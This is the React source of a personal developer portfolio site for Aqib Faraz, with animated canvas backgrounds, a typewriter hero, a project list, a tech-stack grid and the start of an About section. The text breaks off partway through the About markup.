import { useState, useEffect, useRef } from "react";
import { BrowserRouter as Router, Routes, Route, useLocation } from "react-router-dom";
import BlogList from "./blog/BlogList";
import BlogPost from "./blog/BlogPost";
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

const aqibPhoto = "/aqib-photo.png";

// ─── DATA ─────────────────────────────────────────────────────────────────────
const ROLES = [
  "Full-Stack Developer",
  "AI & Automation Engineer",
  "MERN Stack Specialist",
  "Python Scraping Expert",
  "Remote-First Builder",
];

const PROJECTS = [
  {
    id: "01", title: "AI Scraping Engine",
    tags: ["Python", "NLP", "Selenium", "BeautifulSoup"],
    desc: "Automated data pipeline extracting, cleaning and classifying web data at scale using NLP — eliminating 90% of manual data entry.",
    metric: "10× faster", year: "2024",
  },
  {
    id: "02", title: "MERN SaaS Platform",
    tags: ["React", "Node.js", "MongoDB", "Stripe"],
    desc: "Multi-tenant SaaS with role-based access, real-time dashboards, and billing. Shipped end-to-end in 6 weeks.",
    metric: "6 wk delivery", year: "2024",
  },
  {
    id: "03", title: "Flutter Logistics App",
    tags: ["Flutter", "Dart", "Firebase"],
    desc: "Cross-platform mobile app for real-time logistics tracking with offline support and live map views.",
    metric: "4.8★ rating", year: "2023",
  },
  {
    id: "04", title: "ML Price Predictor",
    tags: ["Python", "Scikit-learn", "FastAPI"],
    desc: "Regression model trained on historical market data served as a live FastAPI endpoint.",
    metric: "82% accuracy", year: "2023",
  },
];

const STACK = [
  { name: "React.js", cat: "Frontend" }, { name: "Node.js", cat: "Backend" },
  { name: "Python", cat: "Backend" }, { name: "Flutter", cat: "Mobile" },
  { name: "MongoDB", cat: "Database" }, { name: "PostgreSQL", cat: "Database" },
  { name: "Selenium", cat: "Automation" }, { name: "BeautifulSoup", cat: "Automation" },
  { name: "NLP / ML", cat: "AI" }, { name: "FastAPI", cat: "Backend" },
  { name: "REST APIs", cat: "Integration" }, { name: "HTML/CSS/JS", cat: "Frontend" },
];

const STATS = [
  { val: "50+", label: "Projects" }, { val: "1+yr", label: "Experience" },
  { val: "3", label: "Continents" }, { val: "100%", label: "Remote" },
];

// ─── HOOKS ────────────────────────────────────────────────────────────────────
function useTypewriter(words) {
  const [text, setText] = useState("");
  const [wi, setWi] = useState(0);
  const [ci, setCi] = useState(0);
  const [del, setDel] = useState(false);
  useEffect(() => {
    const w = words[wi];
    const isPausing = !del && ci > w.length;
    const delay = isPausing ? 1600 : del ? 42 : 88;
    const t = setTimeout(() => {
      if (isPausing) { setDel(true); return; }
      if (!del && ci <= w.length) { setText(w.slice(0, ci)); setCi(c => c + 1); }
      else if (del && ci >= 0) { setText(w.slice(0, ci)); setCi(c => c - 1); }
      else { setDel(false); setWi(i => (i + 1) % words.length); }
    }, delay);
    return () => clearTimeout(t);
  }, [ci, del, wi, words]);
  return text;
}

function useInView(threshold = 0.1) {
  const ref = useRef(null);
  const [inView, setInView] = useState(false);
  useEffect(() => {
    const obs = new IntersectionObserver(
      ([e]) => { if (e.isIntersecting) setInView(true); },
      { threshold }
    );
    if (ref.current) obs.observe(ref.current);
    return () => obs.disconnect();
  }, [threshold]);
  return [ref, inView];
}

function useMouse() {
  const [pos, setPos] = useState({ x: -300, y: -300 });
  useEffect(() => {
    const h = e => setPos({ x: e.clientX, y: e.clientY });
    window.addEventListener("mousemove", h);
    return () => window.removeEventListener("mousemove", h);
  }, []);
  return pos;
}

function useScrollY() {
  const [y, setY] = useState(0);
  useEffect(() => {
    const h = () => setY(window.scrollY);
    window.addEventListener("scroll", h, { passive: true });
    return () => window.removeEventListener("scroll", h);
  }, []);
  return y;
}

function useIsMobile() {
  const [m, setM] = useState(false);
  useEffect(() => {
    const check = () => setM(window.innerWidth < 768);
    check();
    window.addEventListener("resize", check);
    return () => window.removeEventListener("resize", check);
  }, []);
  return m;
}

// ─── GRID CANVAS ─────────────────────────────────────────────────────────────
function GridCanvas() {
  const ref = useRef(null);
  useEffect(() => {
    const c = ref.current;
    if (!c) return;
    const ctx = c.getContext("2d");
    let raf, t = 0;
    const resize = () => { c.width = c.offsetWidth; c.height = c.offsetHeight; };
    resize();
    window.addEventListener("resize", resize);
    const draw = () => {
      t += 0.003;
      ctx.clearRect(0, 0, c.width, c.height);
      const size = 65;
      for (let x = 0; x <= c.width + size; x += size) {
        const wave = Math.sin(t + x * 0.012) * 4;
        ctx.beginPath(); ctx.moveTo(x + wave, 0); ctx.lineTo(x - wave, c.height);
        ctx.strokeStyle = "rgba(0,204,153,0.032)"; ctx.lineWidth = 0.5; ctx.stroke();
      }
      for (let y = 0; y <= c.height + size; y += size) {
        const wave = Math.cos(t + y * 0.012) * 4;
        ctx.beginPath(); ctx.moveTo(0, y + wave); ctx.lineTo(c.width, y - wave);
        ctx.strokeStyle = "rgba(0,204,153,0.032)"; ctx.lineWidth = 0.5; ctx.stroke();
      }
      for (let x = 0; x < c.width; x += size) {
        for (let y = 0; y < c.height; y += size) {
          const p = (Math.sin(t * 1.8 + x * 0.025 + y * 0.018) + 1) / 2;
          ctx.beginPath(); ctx.arc(x, y, 0.7 + p * 0.8, 0, Math.PI * 2);
          ctx.fillStyle = `rgba(0,204,153,${0.03 + p * 0.08})`; ctx.fill();
        }
      }
      raf = requestAnimationFrame(draw);
    };
    draw();
    return () => { cancelAnimationFrame(raf); window.removeEventListener("resize", resize); };
  }, []);
  return (
    <canvas ref={ref} style={{
      position: "absolute", inset: 0, width: "100%", height: "100%",
      pointerEvents: "none", zIndex: 0,
    }} />
  );
}

// ─── PARTICLE NET ─────────────────────────────────────────────────────────────
function ParticleNet({ mouse }) {
  const ref = useRef(null);
  const mouseRef = useRef(mouse);
  useEffect(() => { mouseRef.current = mouse; }, [mouse]);

  useEffect(() => {
    const c = ref.current;
    if (!c) return;
    const ctx = c.getContext("2d");
    let raf;
    const resize = () => { c.width = c.offsetWidth; c.height = c.offsetHeight; };
    resize();
    window.addEventListener("resize", resize);

    const pts = Array.from({ length: 80 }, () => ({
      x: Math.random() * window.innerWidth,
      y: Math.random() * window.innerHeight,
      vx: (Math.random() - 0.5) * 0.35,
      vy: (Math.random() - 0.5) * 0.35,
      r: Math.random() * 1.4 + 0.4,
    }));

    const draw = () => {
      const m = mouseRef.current;
      ctx.clearRect(0, 0, c.width, c.height);
      pts.forEach(p => {
        p.x += p.vx; p.y += p.vy;
        if (p.x < 0 || p.x > c.width) p.vx *= -1;
        if (p.y < 0 || p.y > c.height) p.vy *= -1;
        const dx = p.x - m.x, dy = p.y - m.y;
        const dist = Math.sqrt(dx * dx + dy * dy);
        if (dist < 90) { p.x += dx * 0.015; p.y += dy * 0.015; }
        ctx.beginPath(); ctx.arc(p.x, p.y, p.r, 0, Math.PI * 2);
        ctx.fillStyle = "rgba(0,204,153,0.48)"; ctx.fill();
      });

      for (let i = 0; i < pts.length; i++) {
        for (let j = i + 1; j < pts.length; j++) {
          const dx = pts[i].x - pts[j].x, dy = pts[i].y - pts[j].y;
          const d = Math.sqrt(dx * dx + dy * dy);
          if (d < 120) {
            ctx.beginPath(); ctx.moveTo(pts[i].x, pts[i].y); ctx.lineTo(pts[j].x, pts[j].y);
            ctx.strokeStyle = `rgba(0,204,153,${0.1 * (1 - d / 120)})`; ctx.lineWidth = 0.7; ctx.stroke();
          }
        }
        const mdx = pts[i].x - m.x, mdy = pts[i].y - m.y;
        const md = Math.sqrt(mdx * mdx + mdy * mdy);
        if (md < 160) {
          ctx.beginPath(); ctx.moveTo(pts[i].x, pts[i].y); ctx.lineTo(m.x, m.y);
          ctx.strokeStyle = `rgba(0,204,153,${0.22 * (1 - md / 160)})`; ctx.lineWidth = 0.9; ctx.stroke();
        }
      }
      raf = requestAnimationFrame(draw);
    };
    draw();
    return () => { cancelAnimationFrame(raf); window.removeEventListener("resize", resize); };
  }, []);

  return (
    <canvas ref={ref} style={{
      position: "absolute", inset: 0, width: "100%", height: "100%",
      pointerEvents: "none", zIndex: 1,
    }} />
  );
}

// ─── CURSOR ───────────────────────────────────────────────────────────────────
function Cursor({ pos, isMobile }) {
  const [trail, setTrail] = useState({ x: pos.x, y: pos.y });
  useEffect(() => {
    let raf;
    const lerp = () => {
      setTrail(t => ({ x: t.x + (pos.x - t.x) * 0.1, y: t.y + (pos.y - t.y) * 0.1 }));
      raf = requestAnimationFrame(lerp);
    };
    raf = requestAnimationFrame(lerp);
    return () => cancelAnimationFrame(raf);
  }, [pos]);

  if (isMobile) return null;
  return (
    <>
      <div style={{
        position: "fixed", left: pos.x - 4, top: pos.y - 4,
        width: 8, height: 8, borderRadius: "50%",
        background: "#00cc99", pointerEvents: "none", zIndex: 9999,
      }} />
      <div style={{
        position: "fixed", left: trail.x - 20, top: trail.y - 20,
        width: 40, height: 40, borderRadius: "50%",
        border: "1px solid rgba(0,204,153,0.35)",
        pointerEvents: "none", zIndex: 9998,
      }} />
    </>
  );
}

// ─── NAV ──────────────────────────────────────────────────────────────────────
function Nav({ scrollY, isMobile }) {
  const [open, setOpen] = useState(false);
  const location = useLocation();
  const solid = scrollY > 50;
  const links = ["Work", "Stack", "About", "Contact"];

  const isHomePage = location.pathname === "/";

  return (
    <>
      <nav style={{
        position: "fixed", top: 0, left: 0, right: 0, zIndex: 500,
        height: 64, display: "flex", alignItems: "center",
        justifyContent: "space-between",
        padding: "0 clamp(20px,5vw,60px)",
        background: solid ? "rgba(2,6,10,0.95)" : "transparent",
        backdropFilter: solid ? "blur(20px)" : "none",
        borderBottom: solid ? "1px solid rgba(0,204,153,0.07)" : "none",
        transition: "all 0.5s ease",
      }}>
        <a href="/" style={{
          fontFamily: "'Space Mono',monospace", fontSize: 13,
          letterSpacing: "0.24em", color: "#00cc99",
          textTransform: "uppercase", fontWeight: 700,
          textDecoration: "none",
        }}>AF_DEV</a>

        {!isMobile && (
          <div style={{ display: "flex", gap: 36 }}>
            {isHomePage ? (
              <>
                {links.map(l => (
                  <a key={l} href={`#${l.toLowerCase()}`} style={{
                    fontFamily: "'Space Mono',monospace", fontSize: 11,
                    letterSpacing: "0.18em", textTransform: "uppercase",
                    color: "rgba(255,255,255,0.4)", textDecoration: "none",
                    transition: "color 0.2s",
                  }}
                    onMouseEnter={e => e.target.style.color = "#00cc99"}
                    onMouseLeave={e => e.target.style.color = "rgba(255,255,255,0.4)"}
                  >{l}</a>
                ))}
                <a href="/blog" style={{
                  fontFamily: "'Space Mono',monospace", fontSize: 11,
                  letterSpacing: "0.18em", textTransform: "uppercase",
                  color: "rgba(255,255,255,0.4)", textDecoration: "none",
                  transition: "color 0.2s",
                }}
                  onMouseEnter={e => e.target.style.color = "#00cc99"}
                  onMouseLeave={e => e.target.style.color = "rgba(255,255,255,0.4)"}
                >Blog</a>
              </>
            ) : (
              <>
                <a href="/" style={{
                  fontFamily: "'Space Mono',monospace", fontSize: 11,
                  letterSpacing: "0.18em", textTransform: "uppercase",
                  color: "rgba(255,255,255,0.4)", textDecoration: "none",
                  transition: "color 0.2s",
                }}
                  onMouseEnter={e => e.target.style.color = "#00cc99"}
                  onMouseLeave={e => e.target.style.color = "rgba(255,255,255,0.4)"}
                >Home</a>
                <a href="/blog" style={{
                  fontFamily: "'Space Mono',monospace", fontSize: 11,
                  letterSpacing: "0.18em", textTransform: "uppercase",
                  color: location.pathname.startsWith("/blog") ? "#00cc99" : "rgba(255,255,255,0.4)",
                  textDecoration: "none",
                  transition: "color 0.2s",
                }}
                  onMouseEnter={e => e.target.style.color = "#00cc99"}
                  onMouseLeave={e => e.target.style.color = location.pathname.startsWith("/blog") ? "#00cc99" : "rgba(255,255,255,0.4)"}
                >Blog</a>
              </>
            )}
          </div>
        )}

        {!isMobile && (
          <a href="mailto:Aqibfahraz@gmail.com" style={{
            fontFamily: "'Space Mono',monospace", fontSize: 11,
            letterSpacing: "0.15em", textTransform: "uppercase",
            color: "#02060a", background: "#00cc99",
            padding: "9px 20px", textDecoration: "none", fontWeight: 700,
            transition: "opacity 0.2s",
          }}
            onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
            onMouseLeave={e => e.currentTarget.style.opacity = "1"}
          >Hire Me</a>
        )}

        {isMobile && (
          <button onClick={() => setOpen(o => !o)} style={{
            background: "none", border: "none", cursor: "pointer",
            padding: 8, display: "flex", flexDirection: "column", gap: 5,
          }}>
            {[0, 1, 2].map(i => (
              <span key={i} style={{
                display: "block", width: 22, height: 1.5, background: "#00cc99",
                transform: open
                  ? (i === 0 ? "rotate(45deg) translate(4px,4px)" : i === 1 ? "scaleX(0)" : "rotate(-45deg) translate(4px,-4px)")
                  : "none",
                transition: "all 0.3s", transformOrigin: "center",
              }} />
            ))}
          </button>
        )}
      </nav>

      {isMobile && open && (
        <div style={{
          position: "fixed", top: 64, left: 0, right: 0, zIndex: 499,
          background: "rgba(2,6,10,0.98)",
          borderBottom: "1px solid rgba(0,204,153,0.1)",
          padding: "16px 24px 24px",
          backdropFilter: "blur(20px)",
        }}>
          {isHomePage ? (
            <>
              {links.map(l => (
                <a key={l} href={`#${l.toLowerCase()}`} onClick={() => setOpen(false)} style={{
                  display: "block", fontFamily: "'Space Mono',monospace",
                  fontSize: 13, letterSpacing: "0.18em", textTransform: "uppercase",
                  color: "rgba(255,255,255,0.55)", textDecoration: "none",
                  padding: "15px 0", borderBottom: "1px solid rgba(255,255,255,0.04)",
                }}>{l}</a>
              ))}
              <a href="/blog" onClick={() => setOpen(false)} style={{
                display: "block", fontFamily: "'Space Mono',monospace",
                fontSize: 13, letterSpacing: "0.18em", textTransform: "uppercase",
                color: "rgba(255,255,255,0.55)", textDecoration: "none",
                padding: "15px 0", borderBottom: "1px solid rgba(255,255,255,0.04)",
              }}>Blog</a>
            </>
          ) : (
            <>
              <a href="/" onClick={() => setOpen(false)} style={{
                display: "block", fontFamily: "'Space Mono',monospace",
                fontSize: 13, letterSpacing: "0.18em", textTransform: "uppercase",
                color: "rgba(255,255,255,0.55)", textDecoration: "none",
                padding: "15px 0", borderBottom: "1px solid rgba(255,255,255,0.04)",
              }}>Home</a>
              <a href="/blog" onClick={() => setOpen(false)} style={{
                display: "block", fontFamily: "'Space Mono',monospace",
                fontSize: 13, letterSpacing: "0.18em", textTransform: "uppercase",
                color: location.pathname.startsWith("/blog") ? "#00cc99" : "rgba(255,255,255,0.55)",
                textDecoration: "none",
                padding: "15px 0", borderBottom: "1px solid rgba(255,255,255,0.04)",
              }}>Blog</a>
            </>
          )}
          <a href="mailto:Aqibfahraz@gmail.com" style={{
            display: "inline-block", marginTop: 20,
            fontFamily: "'Space Mono',monospace", fontSize: 11,
            letterSpacing: "0.15em", textTransform: "uppercase",
            color: "#02060a", background: "#00cc99",
            padding: "12px 26px", textDecoration: "none", fontWeight: 700,
          }}>Hire Me</a>
        </div>
      )}
    </>
  );
}

// ─── HERO ─────────────────────────────────────────────────────────────────────
function Hero({ mouse, isMobile }) {
  const typed = useTypewriter(ROLES);
  const [vis, setVis] = useState(false);
  useEffect(() => { const t = setTimeout(() => setVis(true), 150); return () => clearTimeout(t); }, []);

  return (
    <section id="hero" style={{
      position: "relative", minHeight: "100vh",
      display: "flex", flexDirection: "column",
      justifyContent: "center",
      padding: "80px clamp(20px,5vw,60px) 60px",
      overflow: "hidden",
    }}>
      <GridCanvas />
      <ParticleNet mouse={mouse} />

      {/* Orbs */}
      <div style={{
        position: "absolute", top: "18%", right: "10%",
        width: "clamp(200px,30vw,450px)", height: "clamp(200px,30vw,450px)",
        borderRadius: "50%",
        background: "radial-gradient(circle, rgba(0,204,153,0.07) 0%, transparent 70%)",
        pointerEvents: "none", zIndex: 0,
        animation: "orbFloat 9s ease-in-out infinite",
      }} />
      <div style={{
        position: "absolute", bottom: "10%", left: "3%",
        width: "clamp(150px,20vw,300px)", height: "clamp(150px,20vw,300px)",
        borderRadius: "50%",
        background: "radial-gradient(circle, rgba(0,204,153,0.04) 0%, transparent 70%)",
        pointerEvents: "none", zIndex: 0,
        animation: "orbFloat 7s ease-in-out infinite reverse",
      }} />

      {!isMobile && (
        <div style={{
          position: "absolute", right: "22%", top: 0, bottom: 0,
          width: 1,
          background: "linear-gradient(to bottom, transparent 0%, rgba(0,204,153,0.18) 30%, rgba(0,204,153,0.18) 70%, transparent 100%)",
          zIndex: 0,
        }} />
      )}

      {/* Ghost letters */}
      <div style={{
        position: "absolute", right: isMobile ? "-5%" : "2%", top: "50%",
        transform: "translateY(-50%)",
        fontFamily: "'Plus Jakarta Sans',sans-serif",
        fontSize: "clamp(120px,22vw,320px)", fontWeight: 800,
        color: "rgba(0,204,153,0.022)", lineHeight: 1,
        userSelect: "none", zIndex: 0, letterSpacing: "-0.06em",
        pointerEvents: "none",
      }}>AF</div>

      <div style={{
        position: "relative", zIndex: 2, maxWidth: 860,
        opacity: vis ? 1 : 0,
        transform: vis ? "none" : "translateY(44px)",
        transition: "all 1.1s cubic-bezier(0.16,1,0.3,1)",
      }}>
        {/* Badge */}
        <div style={{
          display: "flex", alignItems: "center", gap: 14, marginBottom: 32,
          opacity: vis ? 1 : 0, transition: "opacity 0.9s ease 0.25s",
        }}>
          <span style={{ width: 36, height: 1, background: "#00cc99", display: "inline-block", flexShrink: 0 }} />
          <span style={{
            fontFamily: "'Space Mono',monospace", fontSize: "clamp(9px,1.1vw,11px)",
            letterSpacing: "0.28em", color: "#00cc99", textTransform: "uppercase",
          }}>Karachi · Remote · Available Now</span>
        </div>

        {/* Name */}
        <h1 style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif",
          fontSize: "clamp(54px,9vw,112px)", fontWeight: 800,
          lineHeight: 0.92, color: "#eef2f6",
          margin: "0 0 22px", letterSpacing: "-0.035em",
        }}>
          <span style={{
            display: "block",
            opacity: vis ? 1 : 0, transform: vis ? "none" : "translateX(-28px)",
            transition: "all 0.95s cubic-bezier(0.16,1,0.3,1) 0.1s",
          }}>Aqib</span>
          <span style={{
            display: "block", color: "#00cc99",
            opacity: vis ? 1 : 0, transform: vis ? "none" : "translateX(-28px)",
            transition: "all 0.95s cubic-bezier(0.16,1,0.3,1) 0.22s",
          }}>Faraz<span style={{ color: "#eef2f6" }}>.</span></span>
        </h1>

        {/* Typewriter */}
        <div style={{
          fontFamily: "'Space Mono',monospace",
          fontSize: "clamp(13px,1.8vw,19px)",
          color: "rgba(255,255,255,0.4)",
          marginBottom: 52, minHeight: 30,
          opacity: vis ? 1 : 0, transition: "opacity 0.9s ease 0.5s",
        }}>
          <span style={{ color: "#00cc99" }}>›</span>{" "}{typed}
          <span style={{
            display: "inline-block", width: 2, height: "1em",
            background: "#00cc99", marginLeft: 3,
            verticalAlign: "middle", animation: "blink 0.85s step-end infinite",
          }} />
        </div>

        {/* CTAs */}
        <div style={{
          display: "flex", gap: 14, flexWrap: "wrap",
          opacity: vis ? 1 : 0, transition: "opacity 0.9s ease 0.7s",
        }}>
          <a href="#work" style={{
            fontFamily: "'Space Mono',monospace",
            fontSize: "clamp(11px,1.2vw,12px)", letterSpacing: "0.18em",
            textTransform: "uppercase", background: "#00cc99", color: "#02060a",
            padding: "14px clamp(22px,2.5vw,32px)", textDecoration: "none", fontWeight: 700,
            transition: "opacity 0.2s",
          }}
            onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
            onMouseLeave={e => e.currentTarget.style.opacity = "1"}
          >View Work ↓</a>
          <a href="mailto:Aqibfahraz@gmail.com" style={{
            fontFamily: "'Space Mono',monospace",
            fontSize: "clamp(11px,1.2vw,12px)", letterSpacing: "0.18em",
            textTransform: "uppercase", background: "transparent", color: "#eef2f6",
            padding: "14px clamp(22px,2.5vw,32px)", textDecoration: "none", fontWeight: 700,
            border: "1px solid rgba(255,255,255,0.14)", transition: "border-color 0.3s",
          }}
            onMouseEnter={e => e.currentTarget.style.borderColor = "rgba(0,204,153,0.5)"}
            onMouseLeave={e => e.currentTarget.style.borderColor = "rgba(255,255,255,0.14)"}
          >Get In Touch</a>
        </div>
      </div>

      {/* Scroll indicator */}
      <div style={{
        position: "absolute", bottom: 40, left: "clamp(20px,5vw,60px)",
        display: "flex", alignItems: "center", gap: 12, opacity: 0.38, zIndex: 2,
      }}>
        <div style={{
          width: 1, height: 56,
          background: "linear-gradient(to bottom, rgba(0,204,153,0.9), transparent)",
          animation: "scrollPulse 2.2s ease-in-out infinite",
        }} />
        <span style={{
          fontFamily: "'Space Mono',monospace", fontSize: 9,
          letterSpacing: "0.25em", color: "#fff",
          textTransform: "uppercase", writingMode: "vertical-rl",
        }}>Scroll</span>
      </div>

      <div style={{
        position: "absolute", bottom: 0, left: 0, right: 0, height: 100,
        background: "linear-gradient(to top, #02060a, transparent)",
        zIndex: 3, pointerEvents: "none",
      }} />
    </section>
  );
}

// ─── STATS BAR ────────────────────────────────────────────────────────────────
function StatsBar() {
  const [ref, inView] = useInView();
  return (
    <div ref={ref} style={{
      display: "grid", gridTemplateColumns: "repeat(4,1fr)",
      borderTop: "1px solid rgba(0,204,153,0.09)",
      borderBottom: "1px solid rgba(0,204,153,0.09)",
    }}>
      {STATS.map((s, i) => (
        <div key={i} style={{
          padding: "clamp(20px,4vw,44px) clamp(14px,3vw,40px)",
          borderRight: i < 3 ? "1px solid rgba(0,204,153,0.09)" : "none",
          opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(22px)",
          transition: `all 0.7s ease ${i * 0.1}s`,
          cursor: "default",
        }}
          onMouseEnter={e => e.currentTarget.style.background = "rgba(0,204,153,0.03)"}
          onMouseLeave={e => e.currentTarget.style.background = "transparent"}
        >
          <div style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif",
            fontSize: "clamp(24px,4vw,52px)", fontWeight: 800,
            color: "#00cc99", lineHeight: 1,
          }}>{s.val}</div>
          <div style={{
            fontFamily: "'Space Mono',monospace",
            fontSize: "clamp(8px,0.9vw,11px)", letterSpacing: "0.22em",
            color: "rgba(255,255,255,0.28)", textTransform: "uppercase", marginTop: 8,
          }}>{s.label}</div>
        </div>
      ))}
    </div>
  );
}

// ─── WORK ─────────────────────────────────────────────────────────────────────
function Work() {
  const [ref, inView] = useInView();
  const [hov, setHov] = useState(null);

  return (
    <section id="work" style={{ padding: "clamp(70px,10vw,140px) clamp(20px,5vw,60px)" }}>
      <div ref={ref} style={{
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        <SectionLabel num="02" title="Selected Work" />
        <div style={{ marginTop: "clamp(36px,6vw,72px)" }}>
          {PROJECTS.map((p, i) => (
            <div key={p.id}
              onMouseEnter={() => setHov(i)}
              onMouseLeave={() => setHov(null)}
              style={{
                display: "grid",
                gridTemplateColumns: "clamp(36px,5vw,72px) 1fr",
                gap: "clamp(12px,2.5vw,28px)",
                padding: "clamp(18px,3vw,32px) 0",
                borderBottom: "1px solid rgba(255,255,255,0.04)",
                background: hov === i ? "rgba(0,204,153,0.02)" : "transparent",
                transition: "background 0.35s, opacity 0.7s, transform 0.7s",
                opacity: inView ? 1 : 0,
                transform: inView ? "none" : "translateX(-18px)",
                transitionDelay: `${i * 0.1}s`,
              }}>
              <span style={{
                fontFamily: "'Space Mono',monospace",
                fontSize: "clamp(10px,1.1vw,13px)",
                color: "rgba(0,204,153,0.4)", letterSpacing: "0.1em", paddingTop: 3,
              }}>{p.id}</span>
              <div>
                <div style={{
                  display: "flex", alignItems: "flex-start",
                  justifyContent: "space-between", flexWrap: "wrap", gap: 8, marginBottom: 10,
                }}>
                  <h3 style={{
                    fontFamily: "'Plus Jakarta Sans',sans-serif",
                    fontSize: "clamp(17px,2.4vw,27px)", fontWeight: 700,
                    color: hov === i ? "#00cc99" : "#eef2f6",
                    margin: 0, transition: "color 0.3s", letterSpacing: "-0.02em",
                  }}>{p.title}</h3>
                  <div style={{ display: "flex", gap: 10, alignItems: "center", flexShrink: 0 }}>
                    <span style={{
                      fontFamily: "'Space Mono',monospace",
                      fontSize: "clamp(9px,1vw,11px)", color: "rgba(0,204,153,0.55)",
                      letterSpacing: "0.12em",
                    }}>{p.metric}</span>
                    <span style={{
                      fontFamily: "'Space Mono',monospace",
                      fontSize: "clamp(9px,1vw,11px)", color: "rgba(255,255,255,0.18)",
                      letterSpacing: "0.1em",
                    }}>{p.year}</span>
                  </div>
                </div>
                <p style={{
                  fontFamily: "'Space Mono',monospace",
                  fontSize: "clamp(10px,1.2vw,13px)", lineHeight: 1.9,
                  color: "rgba(255,255,255,0.36)", margin: "0 0 14px", maxWidth: 580,
                }}>{p.desc}</p>
                <div style={{ display: "flex", flexWrap: "wrap", gap: 6 }}>
                  {p.tags.map(t => (
                    <span key={t} style={{
                      fontFamily: "'Space Mono',monospace",
                      fontSize: "clamp(8px,0.8vw,9px)", letterSpacing: "0.14em",
                      textTransform: "uppercase", color: "rgba(0,204,153,0.6)",
                      border: "1px solid rgba(0,204,153,0.16)", padding: "3px 9px",
                    }}>{t}</span>
                  ))}
                </div>
              </div>
            </div>
          ))}
        </div>
      </div>
    </section>
  );
}

// ─── STACK ────────────────────────────────────────────────────────────────────
function StackSection() {
  const [ref, inView] = useInView();
  const [hov, setHov] = useState(null);

  return (
    <section id="stack" style={{
      padding: "clamp(70px,10vw,140px) clamp(20px,5vw,60px)",
      borderTop: "1px solid rgba(0,204,153,0.07)",
      position: "relative", overflow: "hidden",
    }}>
      <div style={{
        position: "absolute", top: "50%", left: "50%",
        transform: "translate(-50%,-50%)",
        width: "clamp(300px,50vw,600px)", height: "clamp(300px,50vw,600px)",
        borderRadius: "50%",
        background: "radial-gradient(circle, rgba(0,204,153,0.04), transparent 65%)",
        pointerEvents: "none",
      }} />
      <div ref={ref} style={{
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease", position: "relative",
      }}>
        <SectionLabel num="03" title="Tech Stack" />
        <div style={{
          marginTop: "clamp(36px,6vw,72px)",
          display: "grid",
          gridTemplateColumns: "repeat(auto-fill,minmax(clamp(110px,13vw,165px),1fr))",
          gap: 1, background: "#02060a",
        }}>
          {STACK.map((s, i) => (
            <div key={i}
              onMouseEnter={() => setHov(i)}
              onMouseLeave={() => setHov(null)}
              style={{
                background: hov === i ? "rgba(0,204,153,0.05)" : "#02060a",
                padding: "clamp(16px,2.2vw,26px) clamp(14px,1.8vw,22px)",
                opacity: inView ? 1 : 0,
                transform: inView ? "none" : "scale(0.9)",
                transition: `background 0.3s, opacity 0.5s ease ${i * 0.035}s, transform 0.5s ease ${i * 0.035}s`,
                cursor: "default",
              }}>
              <div style={{
                fontFamily: "'Space Mono',monospace",
                fontSize: "clamp(7px,0.75vw,9px)", letterSpacing: "0.28em",
                color: "#00cc99", textTransform: "uppercase", marginBottom: 8, opacity: 0.5,
              }}>{s.cat}</div>
              <div style={{
                fontFamily: "'Plus Jakarta Sans',sans-serif",
                fontSize: "clamp(13px,1.4vw,16px)", fontWeight: 700,
                color: hov === i ? "#00cc99" : "#eef2f6", transition: "color 0.3s",
              }}>{s.name}</div>
            </div>
          ))}
        </div>
      </div>
    </section>
  );
}

// ─── ABOUT ────────────────────────────────────────────────────────────────────
function About() {
  const [ref, inView] = useInView();

  return (
    <section id="about" style={{
      padding: "clamp(70px,10vw,140px) clamp(20px,5vw,60px)",
      borderTop: "1px solid rgba(0,204,153,0.07)",
    }}>
      <div ref={ref} style={{
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        <SectionLabel num="04" title="About" />

        <div style={{
          marginTop: "clamp(36px,6vw,72px)",
          display: "grid",
          gridTemplateColumns: "repeat(auto-fit, minmax(280px, 1fr))",
          gap: "clamp(36px,6vw,80px)",
          alignItems: "start",
        }}>

          {/* LEFT: Photo + bio */}
          <div style={{ display: "flex", flexDirection: "column", gap: 32 }}>

            {/* Photo Card */}
            <div style={{ position: "relative", alignSelf: "center" }}>
              {/* Corner accents */}
              <div style={{
                position: "absolute", top: -8, left: -8, width: 28, height: 28,
                borderTop: "2px solid #00cc99", borderLeft: "2px solid #00cc99", zIndex: 2,
              }} />
              <div style={{
                position: "absolute", bottom: -8, right: -8, width: 28, height: 28,
                borderBottom: "2px solid #00cc99", borderRight: "2px solid #00cc99", zIndex: 2,
              }} />
              <div style={{
                position: "absolute", top: -8, right: -8, width: 28, height: 28,
                borderTop: "2px solid rgba(0,204,153,0.3)", borderRight: "2px solid rgba(0,204,153,0.3)", zIndex: 2,
              }} />
              <div style={{
                position: "absolute", bottom: -8, left: -8, width: 28, height: 28,
                borderBottom: "2px solid rgba(0,204,153,0.3)", borderLeft: "2px solid rgba(0,204,153,0.3)", zIndex: 2,
              }} />

              {/* Glow behind image */}
              <div style={{
                position: "absolute", inset: -1,
                background: "linear-gradient(135deg, rgba(0,204,153,0.15), transparent 60%)",
                zIndex: 0,
              }} />

              <img
                src={aqibPhoto}
                alt="Aqib Faraz"
                style={{
                  width: "clamp(200px,28vw,320px)",
                  height: "clamp(240px,34vw,380px)",
                  objectFit: "cover",
                  objectPosition: "top center",
                  display: "block",
                  position: "relative", zIndex: 1,
                  filter: "grayscale(20%) contrast(1.05)",
                  transition: "filter 0.4s ease",
                }}
                onMouseEnter={e => e.target.style.filter = "grayscale(0%) contrast(1.1)"}
                onMouseLeave={e => e.target.style.filter = "grayscale(20%) contrast(1.05)"}
              />

              {/* Status badge over image */}
              <div style={{
                position: "absolute", bottom: 16, left: 16, right: 16,
                background: "rgba(2,6,10,0.85)", backdropFilter: "blur(8px)",
                border: "1px solid rgba(0,204,153,0.2)",
                padding: "10px 14px", zIndex: 3,
                display: "flex", alignItems: "center", gap: 8,
              }}>
                <span style={{
                  width: 7, height: 7, borderRadius: "50%", background: "#00cc99",
                  boxShadow: "0 0 10px #00cc99", display: "inline-block",
                  animation: "pulse 2s ease-in-out infinite", flexShrink: 0,
                }} />
                <span style={{
